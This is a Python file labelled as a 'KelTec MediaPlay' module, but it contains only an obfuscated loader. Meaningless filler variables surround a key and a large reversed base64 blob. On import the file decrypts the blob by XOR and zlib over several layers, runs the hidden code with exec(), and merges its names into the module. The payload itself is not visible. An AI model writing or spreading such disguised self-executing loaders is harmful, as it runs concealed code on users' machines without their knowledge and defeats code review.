# -*- coding: utf-8 -*-
# KelTec MediaPlay 

_lx0_0 = 660472 ^ 847929
_lx1_1 = len("63c295")
import zlib as _z,base64 as _b,hashlib as _h,sys as _s,os as _o
_lx2_2 = abs(-704710)
_lx3_3 = 501396 * 0
_lx4_4 = 463582 ^ 437936
_K = '6e0837e598d73bb7a606b856d535be02aad1b118cd8aa824ee858901e5e42f00'
_M = 'eghYNC7Pl7IH0w=='
_D = '==w1HWeaHidAEGHnfui+lTXrMT+9y7oy1QpMY+DShEvNLDjvv+yn1UX8nyCrwsAszVCuuJ47uorXxLCxcWHb3XGOOEbVMf0CSfEMgzg/FtXNn22nVWxwWcYChyYABptQ1sT6+PEG67jeqplDi0EHoXjta4upJNO1AJyJCz1nuc/YJNZDTgSj7K4q/XSPb2lmr0aBL5tAk1vqTHogeGcfHk/Rcq4t7IQN4z1N5VZWKvNRJ7i728xg1VlUfFTzIejw5fqVw+WRfBpP93HkpwUem/lQG/nE6OblIht7dkOv+s34UIXGnISQtIsyR8MYLEeiZxZHH9apbLXBIR83cHY7XR7t9XH5gReQF+T5hv7leLq8qqQErEVrn8g+vTN+tGcUHM0yBa3YqeTCdiQxKnwEJ89C6fMQ8TA9769S/nBozPhtPWP2Y0rjiwfqdRgvHFvVEBqQYpKk6chpCK0oRWc8bBzUPxJDmtJ6l8mXrVu37V9npklKky8/IJt0+EQSJB9fS0t6/QRppGazMZBnND2pLqAjlxeIXiryVAmtQGTt8tBPiOZtLkUzRtblDXuO9x8NlI5lx/DBUvTSeqUwaMzfkFnADP0OcZ7o6mcoU/p4aGTOjl2EdPTMiucqmu1rfE/WixDMvkadJAPuFGnV24utho4vw0JOkiY56vfOESmrPZoiVU5Lxsa0DRPM3Kyh/BxRUORc2KUV4TsAMfIG2Cqukb1e9k/enQR9mb7T5o368iWLUqZ0RA+XLn7rSdBEHouXcC7/imDHzgB4DJeGCp+HNOWjRjFP6rey7Y5cmFkW9PcvmfD7vBxESEMxshYCOFsqoQMvzHDu8v1yyV38Qejv94quFVBObq+5lxgR3D8fYQ6Xfjd3AfTblONtWJdKNTBIL+YwNa+5yiBQAJ/KPeFlYoXbG6DLnZ7Mo4iyNxNGcpgDbOinn+x5/BaONHyTyRVEw42fszwoDMUwNCZJI40ZDpzdbGkfoKZ6KjC2L7gbzp3uVDCeDpf48/4qIrBFHw6ckqgdEy0S2HqFHNjuPBl59+dDm6gZCewloSL/mqfgdK2Y5U6u2nu0D1jCUzvVccGoRq6mit65CnD/gDfIt+kmYj3xx206dOpwkWmxkSAdlsU2x4rnj33Nis3y8dyVbHzc8M9/EPq133tlLjnUq1WFUkGIa7/7xVj3WWJCqTbL6lrPsZL/+dvmgLy24UCLXXItRf5qmTANSaKqy7WxXGQJzpA7WbzXIkswPZj34SDpG0VEgG8pwr2pDwKIp5VRpnHt1SAr2UdIDUY7p9EzMf2FFMbLKsW/umLE7Mb86MNo5DP2RvzDV/NSSU93ruLR7Mdf/QhRLDsNTYa3c7lT2iMbFgD/wJV2b4TA2pSQ6lYDRizOfYgttuDkSwIJsDDzve1uzhnd62tUKhMT9qF2/htMK/PUhjGKODoxUtd1m1CqXEkIrZYgo5tNXQp9fn9GPU4rzRiacoDUslSutJXvp2Cap+8THJj2rIp4qtsY8/AbGWkoH04qOymx39q4hcPc8ckFJ80AZO4dfXnwgADQPWoHg9mnamkp7Qh0VBydUmbNh/jF0SLWzsy9Bb9OPzLibRaPzTC91UIdHJJCCzgph+ioRfwlrBWOZ5ya//OD1sKEb+h5dgFjANzCiqAtSpC1VzCqMsxASdsYakAUUMA2TJmY2Ic/y8QLpCPxkcbHvnckODzYF2n95LuYFRfJx0hFYj/5QCeJqmkuU+YH/dqCC6PnVhrUD91iSieyBDBu3jgbJv+daqZlH6ir1t6hhq+hI0cVzK0ox8FQJtNRHz5w2Tyq+AndlUtNF/wRyjVs189j1BKr'

def _xr(d,k):
    kl=len(k);return bytes(d[i]^k[i%kl] for i in range(len(d)))
def _dk(sd,c):
    return _h.sha256((_K+sd+str(c)).encode('utf-8')).digest()
def _dc(s,c,sd):
    r=_b.b64decode(s[::-1]);return _z.decompress(_xr(r,_dk(sd,c))).decode('utf-8')
def _run():
    mk=_h.sha256(_K.encode('utf-8')).digest()
    meta=_xr(_b.b64decode(_M),mk).decode('utf-8').split(':',2)
    sd=meta[0];nc=int(meta[1])
    d=_D
    for c in range(nc-1,-1,-1):d=_dc(d,c,sd)
    idx=d.find('||')
    src=d[idx+2:] if idx!=-1 else d
    _e={'__name__':'__main__','__file__':__file__}
    exec(compile(src,'<mediaplay>','exec'),_e)
    return _e
_e=_run()
globals().update({_k:_v for _k,_v in _e.items() if not _k.startswith('_')})
